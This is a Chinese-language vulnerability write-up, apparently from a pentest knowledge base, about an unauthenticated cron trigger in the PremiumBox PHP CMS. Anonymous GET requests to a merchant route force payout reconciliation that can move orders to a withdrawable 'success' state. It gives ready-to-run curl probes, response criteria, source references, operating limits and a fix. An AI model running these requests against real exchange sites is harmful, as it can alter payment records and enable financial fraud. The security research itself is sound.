# PremiumBox `/merchant-<script>_cron.html` 零认证触发 paymerchant 出款对账

## 0. 一句话
PremiumBox 的商户支付插件分发器把 `merchant-<hook>.html` 交给 `has_filter('premium_merchant_'.$pn_action)` 判断，命中即 `do_action`，**无 caps、无 hash、无 nonce**；出款脚本实例在 `$cron==1` 时注册的 `premium_merchant_ap_<script>_cron` 钩子因此可被任何匿名者 GET 触发，执行 `paymerchant_cron()` 全量扫描 `status='coldsuccess'` 的订单并向支付商核对，回 SUCCESS 即把订单写成 `success`（资金可提取态）。

## 1. 与库里相邻条目的边界（先看，避免混用）
| 条目 | 入口 | 机理 | 权限面 |
|---|---|---|---|
| PremiumBox /cron.html + /cron-&lt;action&gt;.html（check_hash_cron fail-open） | 系统 cron 调度器 | `PN_HASH_CRON` 未定义 → 恒返回 1 → 进入 `moduls/*/cron.php` 的 `pn_*` 函数（26 个，系统身份） | 系统级任务，含删除订单库的函数 |
| **本条** | `/merchant-<script>_cron.html` | `premium_merchant_ap_<script>_cron` 钩子按「脚本 cron 开关 × 实例 status==1」注册，分发器只做 `has_filter` 判断 | 单支付脚本的**出款对账**逻辑 |
| PremiumBox /merchant-&lt;hook&gt;_success.html（200/437B vs 501/0B） | 同一 merchant- 路由族 | 静态 success 页存在性 oracle | 仅信息泄露 |

三者端点前缀相近但代码路径、注册条件、影响完全不同，**不要互相替代**。

## 2. 前置
- 目标跑 PremiumBox（PHP CMS，存在 `premium/`、`moduls/` 目录）。
- 该脚本有 `status==1` 的已启用出款实例（可先用同族 `/merchant-<script>_status.html` 或 success 钩子 200 侧证）。
- 零账号零 Cookie；`curl --noproxy '*'` 直连（该族目标走平台 mitm 代理常 502 → 000 假阴性）。
- 响应是 cp1251 编码，读正文前 `iconv -f cp1251 -t utf-8`。

## 3. 三发定性（务必按此顺序，且**只用随机名做对照**）
```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 阴性基线：随机钩名 → 期望 501 / 0B（建立「未注册即 501」语义）
curl -sk --noproxy '*' -A "$UA" -o n.bin -w 'NEG  %{http_code} %{size_download}\n' \
  "$T/merchant-zzq$(date +%s)_cron.html"

# ② 漏洞主体：目标脚本实例 → 期望 200 / 18B / 「Выполнено」
curl -sk --noproxy '*' -A "$UA" -o p.bin -w 'HIT  %{http_code} %{size_download}\n' \
  "$T/merchant-ap_<script>_cron.html"
iconv -f cp1251 -t utf-8 p.bin; echo

# ③ 机制对照：同一脚本但 cron=0（或另一已启用但未开 cron 的脚本）→ 期望 501 / 0B
curl -sk --noproxy '*' -A "$UA" -o c.bin -w 'CTRL %{http_code} %{size_download}\n' \
  "$T/merchant-ap_<script_with_cron_0>_cron.html"
```

## 4. 判据
1. **501 / 0B** = 钩子未注册（不是 404，说明框架对未匹配路由统一兜底）；
2. **200 / 18B / 「Выполнено」** = 钩子已注册且 `paymerchant_cron()` 执行到函数末尾（该文案只在函数尾部 `_e('Done','pn')` 输出）；
3. **同脚本 `_success.html` 200 但 `_cron.html` 501** ⇒ 脚本已启用但 `cron=0`，正确排除「凡 ap_* 都注册」的误判；
4. 三档 must 全部对齐才算定性完成——只做第 ② 发无法排除「200 是 SPA/兜底页」。

## 5. 源码依据（判读与复用锚点）
- `paymerch_func.php:479-490`：`$cron==1` 时 `add_action('premium_merchant_ap_'.$id.'_cron'.hash_url($id,'ap'), array($this,'paymerchant_cron'))`；`hash_url()` 全树无定义 ⇒ 后缀为空串 ⇒ 钩名 `premium_merchant_ap_<id>_cron`。
- `premium/includes/merch_class.php:176-192`：`get_ids()` 仅在 `script==$script && intval(status)==1` 时把 extlist 键入列 ⇒ 钩子注册 ⟺ 该脚本存在 `status==1` 实例。
- `premium/includes/init_page.php:100-116`：`^merchant-([a-zA-Z0-9\_]+)\.html?$` 命中 → `status_header(501)` → `do_action('premium_merchants')` → `has_filter('premium_merchant_'.$pn_action)` 命中才 `status_header(200)` + `do_action`。**无 caps、无 hash、无 nonce**。
- `paymerch_func.php:521-529`：`paymerchant_cron()` → `key_for_url('_cron','ap_')` → `get_file_data` → `$this->cron(...)` → `_e('Done','pn')`。

## 6. 危害面（源码定死）
`odysseq` 一类出款脚本的 `cron()` 执行：
```sql
SELECT * FROM wp_exchange_bids WHERE status='coldsuccess' AND m_out='<script>'
```
逐单调用 `https://api.odysseq.com/partner/v1/json` 的 `payment.status`（`Authorization: Bearer <TOKEN>`），远端回 `SUCCESS` 即 `set_bid_status('success',$item->id,$params)`。
⇒ 匿名者可在任意时刻、任意频率强制驱动一次**全量出款对账**，把该实例下所有 `coldsuccess` 订单批量推进到 `success`（资金可提取态），无需任何账号。

## 7. 安全操作边界（务必遵守）
- **不要在线枚举真实钩名**：该分发器没有「只判存在」的探针，名字一旦命中就**立即执行**函数体。
- 只做到 §3 的第 ①/②/③ 三发；第 ② 发若已回 200/18B 即定性完成，**不要重复触发**（每次都是一次全量对账）。
- 若必须评估单脚本破坏力，用源码静态读，不要在生产上跑。
- 本轮未造成写入的前提是目标侧 `coldsuccess AND m_out='odysseq'` 为空集；若不为空，触发即产生真实状态变更 ⇒ 定级应升到 high。

## 8. 失败原因对照
| 现象 | 原因 / 处理 |
|---|---|
| 全部 200 且体积很大 | 命中 SPA 兜底页；比对正文而非只看状态码 |
| 全部 404 | rewrite 未开启或路由前缀不同（试 `/payment/merchant-...`） |
| 501 带 HTML 正文 | 中间层（CDN/WAF）生成的，不是源站语义 |
| 502 / 000 / TLS EOF | 走了 mitm 代理；改 `--noproxy '*'` |
| 正文乱码 | cp1251，`iconv -f cp1251 -t utf-8` 后再读 |
| `_cron.html` 恒 501 但 `_success.html` 200 | 该脚本 `cron=0`，本条不适用；换脚本或收手 |

## 9. 修复
`merchant-<hook>.html` 分发器必须校验调用方身份（后台会话或带签名/时间戳的调度令牌），不要用 `has_filter` 作为唯一判据；`paymerchant_cron` 这类资金状态推进逻辑应只允许内网调度器或带 HMAC + nonce 的请求触发；同时把「未注册路由」与「已注册路由」的响应统一，避免形成存在性 oracle。